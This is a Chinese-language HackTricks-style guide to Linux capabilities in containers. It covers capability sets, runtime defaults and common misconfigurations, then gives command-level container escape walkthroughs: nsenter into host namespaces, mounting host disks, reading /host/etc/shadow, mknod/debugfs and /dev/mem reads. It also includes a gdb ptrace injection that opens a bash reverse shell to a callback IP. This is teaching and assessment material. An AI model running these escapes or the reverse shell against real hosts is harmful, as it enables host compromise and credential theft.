# <span class="translation-source-anchor" id="linux-capabilities-in-containers"></span>容器中的 Linux 能力

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

Linux 能力是容器安全中最重要的组成部分之一，因为它们回答了一个微妙但根本的问题：**容器中的“root”究竟意味着什么？** 在普通 Linux 系统上，UID 0 历来意味着拥有一组非常广泛的特权。在现代内核中，这些特权被拆分为更小的单元，称为能力。即使以 root 身份运行进程，只要移除了相关能力，它仍可能无法执行许多强大的操作。<sup>[[1]](#references)</sup>

容器在很大程度上依赖这一区别。出于兼容性或简便性考虑，许多工作负载仍会以容器内的 UID 0 启动。如果不丢弃能力，这种做法会非常危险。丢弃能力后，容器中的 root 进程仍可执行许多普通的容器内任务，同时无法执行更敏感的内核操作。因此，容器 shell 中显示 `uid=0(root)`，并不自动意味着拥有“主机 root”权限，甚至也不意味着拥有“广泛的内核特权”。能力集决定了这个 root 身份实际上有多大权限。

完整的 Linux 能力参考资料以及许多滥用示例，请参阅：

{{#ref}}
../../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="operation"></span>工作方式

能力由多个集合进行跟踪，包括许可集、有效集、可继承集、环境集和边界集。对于许多容器评估而言，与其关注每个集合在内核中的确切语义，不如先考虑最终的实际问题：**此进程现在能够成功执行哪些特权操作？未来又有哪些提升权限的可能？** <sup>[[1]](#references)</sup>

这很重要，因为许多容器逃逸技术本质上是被伪装成容器问题的能力问题。拥有 `CAP_SYS_ADMIN` 的工作负载可以访问大量内核功能，而这些功能通常不应由普通容器 root 进程触及。如果还共享主机网络命名空间，拥有 `CAP_NET_ADMIN` 的工作负载就会危险得多。如果能够通过共享主机 PID 命名空间查看主机进程，拥有 `CAP_SYS_PTRACE` 的工作负载就会更值得关注。在 Docker 或 Podman 中，这可能表现为 `--pid=host`；在 Kubernetes 中，通常表现为 `hostPID: true`。

换句话说，不能孤立地评估能力集。必须结合命名空间、seccomp 和 MAC 策略一并考量。

## <span class="translation-source-anchor" id="lab"></span>实验

在容器内检查能力的一种直接方法是：

```bash
docker run --rm -it debian:stable-slim bash
apt-get update && apt-get install -y libcap2-bin
capsh --print
```

你也可以将限制更严格的容器与添加了所有能力的容器进行比较：

```bash
docker run --rm debian:stable-slim sh -c 'grep CapEff /proc/self/status'
docker run --rm --cap-add=ALL debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

若要查看精简添加的效果，可以先移除所有能力，再只添加一项能力进行尝试：

```bash
docker run --rm --cap-drop=ALL --cap-add=NET_BIND_SERVICE debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

这些小实验有助于说明，运行时并非只是切换一个名为“privileged”的布尔值，而是在塑造进程实际可用的权限范围。

## <span class="translation-source-anchor" id="high-risk-capabilities"></span>高风险能力

只有当某项操作触及**由主机控制的资源**时，能力才会成为逃逸原语。反复出现的高风险组合包括：

- **`CAP_SYS_ADMIN`** 加上主机 PID、块设备或可写的内核控制路径。加入目标挂载命名空间还需要 `CAP_SYS_CHROOT`；挂载基于块设备的文件系统，则需要在初始用户命名空间中拥有 `CAP_SYS_ADMIN`。
- **`CAP_SYS_PTRACE`** 加上主机 PID 可见性，以及可附加的主机进程。ptrace 注入不需要 `CAP_SYS_ADMIN`。
- **`CAP_DAC_OVERRIDE` 或 `CAP_DAC_READ_SEARCH`** 加上可访问的主机文件系统。这些能力会绕过不同的 DAC 检查，但不会创建主机文件系统视图。
- 初始用户命名空间中的 **`CAP_SYS_MODULE`**，加上受支持且与内核兼容的模块。普通 Linux 容器共用节点内核；虚拟机或用户空间内核运行时则会改变这一边界。
- 初始用户命名空间中的 **`CAP_MKNOD`**，加上设备 cgroup 已允许访问的真实主机设备。创建设备节点不会绕过设备 cgroup。
- **`CAP_SYS_RAWIO`** 加上已暴露且可用的内存、I/O 端口、PCI 或设备控制接口。
- **`CAP_SYS_BOOT`** 加上初始 PID 命名空间，可重启主机；或者具备可用且获准的 kexec 路径，以替换内核。
- 主机网络命名空间中的 **`CAP_NET_ADMIN`**，可直接控制节点网络状态。**`CAP_NET_RAW`** 可能参与特定协议的逃逸，但仅凭原始套接字并不能获得节点 Shell。

`CAP_SYS_CHROOT` 有意未列为独立的逃逸能力。挂载命名空间的 `setns()` 可能需要它；它也能让已可访问的主机目录树更容易使用，但单独使用 `chroot()` 既不会暴露该目录树，也不会授予新的文件系统权限。同样，`CAP_BPF` 和 `CAP_PERFMON` 会暴露强大的遥测能力和内核攻击面，但如果没有其他内核漏洞，它们的常规操作并不构成通用的容器逃逸。

## <span class="translation-source-anchor" id="runtime-usage"></span>运行时的使用

Docker、Podman、基于 containerd 的技术栈以及 CRI-O 都使用能力控制，但默认设置和管理接口各不相同。Docker 通过 `--cap-drop` 和 `--cap-add` 等标志直接提供这些控制。Podman 提供类似的控制，并且通常会将其与无 root 执行结合起来，作为额外的安全层。Kubernetes 通过 Pod 或容器的 `securityContext` 设置能力的添加与移除；较低层的运行时则在 OCI 运行时配置中指定最终的能力集合。LXC 和 Incus 等系统容器环境也依赖能力控制，但它们与主机更广泛的集成，可能会让操作人员放宽默认设置时比面对应用容器更加激进。 <sup>[[2]](#references)</sup> <sup>[[3]](#references)</sup> <sup>[[4]](#references)</sup> <sup>[[5]](#references)</sup> <sup>[[6]](#references)</sup>

这一原则适用于所有这些环境：技术上可以授予的能力，并不一定就应该授予。许多真实事件都始于操作人员仅仅因为工作负载在更严格的配置下运行失败，而团队又需要快速修复，就添加了一项能力。

## <span class="translation-source-anchor" id="misconfigurations"></span>配置错误

最明显的错误是在 Docker/Podman 风格的命令行中使用 **`--cap-add=ALL`**，但这并非唯一的错误。实际上，更常见的问题是为了“让应用正常运行”，授予一两项极其强大的能力，尤其是 `CAP_SYS_ADMIN`，却没有同时了解其对命名空间、seccomp 和挂载的影响。另一个常见的失误是将额外能力与共享主机命名空间结合起来。在 Docker 或 Podman 中，这可能表现为 `--pid=host`、`--network=host` 或 `--userns=host`；在 Kubernetes 中，等效的暴露通常通过工作负载设置体现，例如 `hostPID: true` 或 `hostNetwork: true`。这些组合中的每一种都会改变该能力实际能影响的范围。

管理员也常常认为，只要工作负载没有完全使用 `--privileged`，就仍然受到了实质性限制。有时确实如此，但有时其实际安全态势已经足够接近特权模式，以至于这种区别在操作层面已无关紧要。

## <span class="translation-source-anchor" id="abuse"></span>滥用

首先记录有效能力集、用户命名空间映射、seccomp 状态、命名空间、挂载和设备。脱离这些背景信息，单凭能力名称并不能证明可以逃逸：

```bash
capsh --print
grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
ls -l /proc/self/ns
findmnt
```

### <span class="translation-source-anchor" id="cap_sys_admin-namespaces-and-block-devices"></span>`CAP_SYS_ADMIN`：命名空间和块设备

在可见主机 PID 的情况下，`CAP_SYS_ADMIN` 可以进入主机命名空间。执行挂载命名空间操作还需要调用者所在用户命名空间中的 `CAP_SYS_CHROOT`。

**检查能力和隔离措施：**

```bash
capsh --print | grep -E 'cap_sys_admin|cap_sys_chroot'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
```

**枚举目标：** 从容器/Pod 配置或明确无疑的主机进程列表中确认是否共享主机 PID，然后检查目标命名空间。私有 PID 命名空间中也存在本地 PID 1，因此仅凭它的存在不能证明共享了主机 PID。

```bash
ps -eo pid,user,comm,args
target_pid=1
tr '\0' ' ' <"/proc/${target_pid}/cmdline"; echo
ls -l "/proc/${target_pid}/ns/"{mnt,pid,net,ipc,uts,user}
```

**利用命名空间路径：**

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh
id
findmnt /
```

能力检查必须在拥有目标的用户命名空间中通过。`--pid=host` 或 Kubernetes 的 `hostPID: true` 提供的是可见性，而不是能力。

对于另一条块设备路径，先**枚举**候选设备，再**利用**可访问的文件系统：先以只读方式挂载经过验证的候选设备：

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/vda1  # Replace with the validated candidate.
mkdir -p /mnt/hostdisk
mount -o ro "${node_root_device}" /mnt/hostdisk
cat /mnt/hostdisk/etc/hostname
umount /mnt/hostdisk
```

设备节点必须存在，设备 cgroup 必须允许访问该设备；而挂载块文件系统则要求初始用户命名空间中具有 `CAP_SYS_ADMIN`。已经绑定挂载到 `/host` 的主机根目录，本身就意味着可以访问主机，**无需** `CAP_SYS_ADMIN`；`chroot /host` 只是为了方便，且还需要单独具备 `CAP_SYS_CHROOT`。

### <span class="translation-source-anchor" id="reachable-host-root-direct-filesystem-execution"></span>可访问的主机根目录：直接执行文件系统操作

如果主机根目录已经挂载在 `/host`，先确认挂载状态，然后直接使用现有访问权限。这条路径不依赖 `CAP_SYS_ADMIN`：

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
ls -la /host
chroot /host /bin/bash
```

如果无法使用 `chroot()`，但主机二进制文件与容器的体系结构和加载器兼容，通常可以通过已挂载的目录树调用它：

```bash
/host/bin/bash -p
export PATH=/host/usr/sbin:/host/usr/bin:/host/sbin:/host/bin:$PATH
```

在 `/host` 下直接读写，已经构成对主机文件系统的破坏。`chroot()` 或执行主机二进制文件只会让这种访问更加方便；两者都不会创建主机挂载，也不会绕过只读挂载或 MAC 策略。

### <span class="translation-source-anchor" id="cap_sys_ptrace-host-process-injection"></span>`CAP_SYS_PTRACE`：向主机进程注入代码

在可见主机 PID，且在目标所属用户命名空间中具有 `CAP_SYS_PTRACE` 的情况下，GDB 可以让获准操作的主机进程调用 `system()`。不需要 `CAP_SYS_ADMIN`。

**检查能力和附加控制措施：**

```bash
capsh --print | grep cap_sys_ptrace
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
```

**枚举并选择可丢弃的目标：** 从配置或明确无疑的节点进程列表中确认是否共享主机 PID；绝不要选择 PID 1 或关键守护进程。

```bash
ps -eo pid,user,comm,args
target_pid=<approved-lab-process-pid>
readlink "/proc/${target_pid}/exe"
grep -E '^(Name|Uid|Gid|TracerPid|NoNewPrivs|Seccomp):' \
  "/proc/${target_pid}/status"
```

**利用所选进程：**

```bash
# On a reachable assessment system:
nc -lvnp 4444

# In the container:
callback_ip=192.0.2.10
callback_port=4444
gdb -q -nx -batch -p "${target_pid}" \
  -ex "call (int) system(\"bash -c 'bash -i >& /dev/tcp/${callback_ip}/${callback_port} 0>&1'\")" \
  -ex detach
```

目标必须可附加，并且具有可用的 `system()` 符号和 Bash 载荷路径。Yama、不可转储状态、seccomp、用户命名空间和 MAC 策略都可能阻断这条攻击链。GDB 附加后会暂停目标进程，因此只能使用可随时丢弃的实验室进程。

### <span class="translation-source-anchor" id="cap_dac_override-and-cap_dac_read_search-protected-host-files"></span>`CAP_DAC_OVERRIDE` 和 `CAP_DAC_READ_SEARCH`：受保护的主机文件

这些能力不会暴露主机文件系统。如果 `/host` 已经是主机挂载点，`CAP_DAC_READ_SEARCH` 可以绕过读取/搜索 DAC 检查，而 `CAP_DAC_OVERRIDE` 还可以绕过常规写入检查：

**检查这些能力：**

```bash
capsh --print | grep -E 'cap_dac_override|cap_dac_read_search'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**枚举暴露的主机文件系统及目标权限：**

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
stat -c 'owner=%u:%g mode=%A path=%n' \
  /host/etc/shadow /host/root /host/var/lib/kubelet 2>/dev/null
find /host/var/lib/kubelet -maxdepth 3 -type f -readable -ls 2>/dev/null | head
```

在可随时丢弃的实验环境中**测试读取和写入绕过能力**：

```bash
head -n 1 /host/etc/shadow
printf 'DAC proof from uid=%s\n' "$(id -u)" >/host/root/ht-dac-proof
rm /host/root/ht-dac-proof
```

只读挂载和 LSM 规则仍然适用。`CAP_DAC_READ_SEARCH` 也授权调用 `open_by_handle_at()`，但要实现 Shocker 这类逃逸，还需要针对同一底层文件系统的挂载文件描述符、有效或可发现的句柄、兼容的文件系统/存储布局，并且不能受到运行时或 LSM 的阻拦。它并不能让你任意访问挂载命名空间之外的所有文件系统。

### <span class="translation-source-anchor" id="cap_sys_module-shared-kernel-execution"></span>`CAP_SYS_MODULE`：在共享内核中执行代码

在普通 Linux 容器中，被接受的模块会在共享的主机内核中运行。

**检查能力及用户命名空间范围：**

```bash
capsh --print | grep cap_sys_module
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**列出加载模块的前提条件：**

```bash
uname -r
cat /proc/sys/kernel/modules_disabled
cat /sys/kernel/security/lockdown 2>/dev/null
grep -E 'CONFIG_MODULES=|CONFIG_MODULE_SIG(_FORCE)?=' \
  "/boot/config-$(uname -r)" 2>/dev/null
modinfo /lab/ht-proof.ko
```

**仅在可随时丢弃的节点上，使用兼容且经过预先审查的验证模块进行利用：**

```bash
insmod /lab/ht-proof.ko
grep '^ht_proof ' /proc/modules
rmmod ht_proof
```

该能力必须在初始用户命名空间中生效。内核版本和配置、模块签名、锁定模式、seccomp 及 LSM 策略都必须允许加载模块。Kata、gVisor、Hyper-V 隔离及类似运行时会改变工作负载所能触及的内核边界。

### <span class="translation-source-anchor" id="cap_mknod-create-a-permitted-device-handle"></span>`CAP_MKNOD`：创建获准的设备句柄

`CAP_MKNOD` 可以创建设备节点，但不能绕过设备 cgroup。设备创建不受命名空间隔离，因此该能力必须在初始用户命名空间中生效。

**检查能力及用户命名空间范围：**

```bash
capsh --print | grep cap_mknod
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**列出实际设备、它们的主/次设备号，以及任何可见的 cgroup v1 允许列表：**

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS 2>/dev/null
for device_file in /sys/class/block/*/dev; do
  printf '%s %s\n' "${device_file}" "$(cat "${device_file}")"
done
cat /sys/fs/cgroup/devices/devices.list 2>/dev/null
```

**以只读方式利用经过验证的 ext 系列候选项：**

```bash
node_block_name=vda1                       # Replace with the validated candidate.
device_numbers=$(cat "/sys/class/block/${node_block_name}/dev")
device_major=${device_numbers%:*}
device_minor=${device_numbers#*:}
mknod /dev/ht-node-root b "${device_major}" "${device_minor}"
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

其他文件系统需要匹配的只读工具；挂载设备还需要 `CAP_SYS_ADMIN`。打开所创建的节点时出现 `Operation not permitted`，通常表示设备 cgroup 仍在阻止访问。在 cgroup v2 下，设备访问通常由 BPF 强制执行，而且不存在 `devices.list` 文件，因此成功打开才是决定性测试。

### <span class="translation-source-anchor" id="cap_sys_rawio-exposed-raw-io-interface"></span>`CAP_SYS_RAWIO`：暴露的原始 I/O 接口

不存在可移植的通用载荷：有效地址及其效果取决于硬件和内核配置。

**检查能力和用户命名空间范围：**

```bash
capsh --print | grep cap_sys_rawio
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**枚举暴露的原始接口、硬件和驱动程序：**

```bash
ls -l /dev/mem /dev/port 2>/dev/null
lspci -nnk 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

**仅使用针对已识别设备和地址范围、且经过批准的证明方式进行利用。** 如果实验室批准使用 `/dev/mem` 接口，此模板可证明节点内存信息泄露，而不输出其内容：

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

地址必须来自实验室的硬件映射，因为读取某些 MMIO 区域可能产生副作用。通用内存写入命令会造成误导且不安全：同一地址在一台机器上可能无害，在另一台机器上却可能控制硬件或内核内存。设备 cgroup、文件系统权限、对 `/dev/mem` 的严格限制、内核锁定、虚拟化和 LSM 策略通常会阻止有效访问。

### <span class="translation-source-anchor" id="cap_sys_boot-namespace-reboot-or-kernel-replacement"></span>`CAP_SYS_BOOT`：命名空间重启或替换内核

在私有 PID 命名空间中，`reboot()` 会终止该命名空间的 init 进程，而不是重启主机。因此，要影响主机，必须位于初始 PID 命名空间中，通常需要共享主机 PID。kexec 路径还需要兼容的内核映像，以及允许执行的锁定/签名策略：

**检查此能力：**

```bash
capsh --print | grep cap_sys_boot
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**枚举 PID 命名空间和 kexec 的前提条件：** 根据工作负载配置确认是否共享主机 PID，因为仅凭 PID 命名空间链接无法确定它是否为节点的初始命名空间。

```bash
ps -p 1 -o pid,user,comm,args
readlink /proc/self/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

**仅在明确要求重启一次性实验室节点的练习中进行利用：**

```bash
sync
reboot -f
```

不要仅为证明拥有该能力，就在共享节点上执行此命令或加载内核。在私有 PID 命名空间中，这只会终止该命名空间的 init 进程，并不能证明会影响主机。

### <span class="translation-source-anchor" id="cap_net_admin-and-cap_net_raw-host-network-paths"></span>`CAP_NET_ADMIN` 和 `CAP_NET_RAW`：主机网络路径

`CAP_NET_ADMIN` 仅影响当前网络命名空间。

**检查能力和隔离措施：**

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**枚举当前网络，并根据工作负载配置确认是否使用主机网络：**

```bash
readlink /proc/self/ns/net
ip -brief address
ip route
nft list ruleset 2>/dev/null || iptables-save 2>/dev/null
```

**以可逆方式测试 `CAP_NET_ADMIN`：** 使用主机网络时，临时接口就是节点接口。

```bash
ip link add ht-net-admin-proof type dummy
ip addr add 192.0.2.1/32 dev ht-net-admin-proof
ip link set ht-net-admin-proof up
ip -brief addr show ht-net-admin-proof
ip link delete ht-net-admin-proof
```

`CAP_NET_RAW` 允许使用 RAW 和 PACKET 套接字，但并不等同于通用的主机 Shell。要**枚举**文档所述的 GCE 攻击链，请检查元数据路由，并捕获明文来宾代理流量是否可被观测：

```bash
ip route get 169.254.169.254
tcpdump -ni any -c 20 'host 169.254.169.254'
```

如果满足相应前提条件，请按 [GCP - 网络 Docker 逃逸](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) 文档所述，**利用**特定环境中的攻击链：捕获请求和序列状态，注入包含 SSH 密钥的伪造元数据响应，然后验证是否能够访问主机。该攻击链要求具备 root 权限、使用主机网络、拥有 `CAP_NET_ADMIN` 和 `CAP_NET_RAW`、GCE 元数据流量为明文，以及来宾代理请求可被竞态利用；较新的传输方式或代理行为可能使其失效。

### <span class="translation-source-anchor" id="local-origin-restrictions-and-interface-addresses"></span>本地来源限制和接口地址

监听器可能会拒绝源地址为 `127.0.0.1` 的连接，却忽略分配给同一网络命名空间的另一个地址。如果可通过该接口访问监听器，请比较环回连接与绑定到现有非环回本地地址的连接。`CAP_NET_ADMIN` 可能允许在当前命名空间中配置接口， 但如果已经分配了合适的地址，就不需要这样做。普通 TCP 连接不需要 `CAP_NET_RAW`。这是源地址分类失败，并不意味着容器逃逸，也不能证明应用会授权特权请求。<sup>[[1]](#references)[[7]](#references)</sup>

对于 WebSocket 侦听器，有效的 HTTP `101 Switching Protocols` 响应表明初始握手已完成；随后出现的应用层错误则可能说明连接已到达处理程序。这两种响应都不能证明身份验证或所请求的操作已成功。<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>检查

进行能力检查的目的不只是转储原始值，还要了解进程是否拥有足够的权限，使其当前的命名空间和挂载状况构成危险。

```bash
capsh --print                    # Human-readable capability sets and securebits
grep '^Cap' /proc/self/status    # Raw kernel capability bitmasks
```

这里值得关注的是：

- `capsh --print` 是发现 `cap_sys_admin`、`cap_sys_ptrace`、`cap_net_admin` 或 `cap_sys_module` 等高风险能力的最简单方法。
- `/proc/self/status` 中的 `CapEff` 行会告诉你当前实际生效的能力，而不只是其他集合中可能具备的能力。
- 如果容器还与主机共享 PID、网络或用户命名空间，或者拥有可写的主机挂载，那么能力转储就显得尤为重要。

收集完原始能力信息后，下一步就是解读。要确认进程是否以 root 身份运行、用户命名空间是否处于活动状态、是否与主机共享命名空间、seccomp 是否正在强制执行，以及 AppArmor 或 SELinux 是否仍对进程施加限制。能力集本身只说明了部分情况，但它往往能解释为什么某种容器逃逸方式奏效，而另一种在表面起点相同的情况下却失败。

## <span class="translation-source-anchor" id="runtime-defaults"></span>运行时默认设置

| 运行时 / 平台 | 默认状态 | 默认行为 | 常见的手动弱化方式 |
| --- | --- | --- | --- |
| Docker Engine | 默认采用精简能力集 | Docker 会保留默认的能力允许列表，并丢弃其余能力 | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--cap-add=ALL`, `--privileged` |
| Podman | 默认采用精简能力集 | Podman 容器默认以非特权方式运行，并采用精简能力模型 | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--privileged` |
| Kubernetes | 除非进行更改，否则继承运行时默认设置 | 如果未指定任何 `securityContext.capabilities`，容器将从运行时获取默认能力集 | `securityContext.capabilities.add`，但未设置 `drop: [\"ALL\"]`、`privileged: true` |
| Kubernetes 下的 containerd / CRI-O | 通常为运行时默认值 | 实际生效的能力集取决于运行时和 Pod 规范 | 与 Kubernetes 行相同；直接进行 OCI/CRI 配置也可以显式添加能力 |

对于 Kubernetes，重要的是 API 并未定义一个通用的默认能力集。如果 Pod 未添加或移除能力，工作负载将继承该节点的运行时默认值。

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [capabilities(7) - Linux 手册页](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [2] [开放容器倡议 - Linux 容器配置](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md#process)
- [3] [Docker Docs - Runtime privilege and Linux capabilities](https://docs.docker.com/engine/containers/run/#runtime-privilege-and-linux-capabilities)
- [4] [Kubernetes 文档 - 为容器设置能力](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/#set-capabilities-for-a-container)
- [5] [Podman 文档 - `--cap-add` 和 `--cap-drop`](https://docs.podman.io/en/latest/markdown/podman-run.1.html#cap-add-capability)
- [6] [Incus 文档 - 安全性](https://linuxcontainers.org/incus/docs/main/explanation/security/)
- [7] [ip(7) - Linux IPv4 协议实现](https://man7.org/linux/man-pages/man7/ip.7.html)
- [8] [RFC 6455 - WebSocket 协议](https://www.rfc-editor.org/rfc/rfc6455.html)
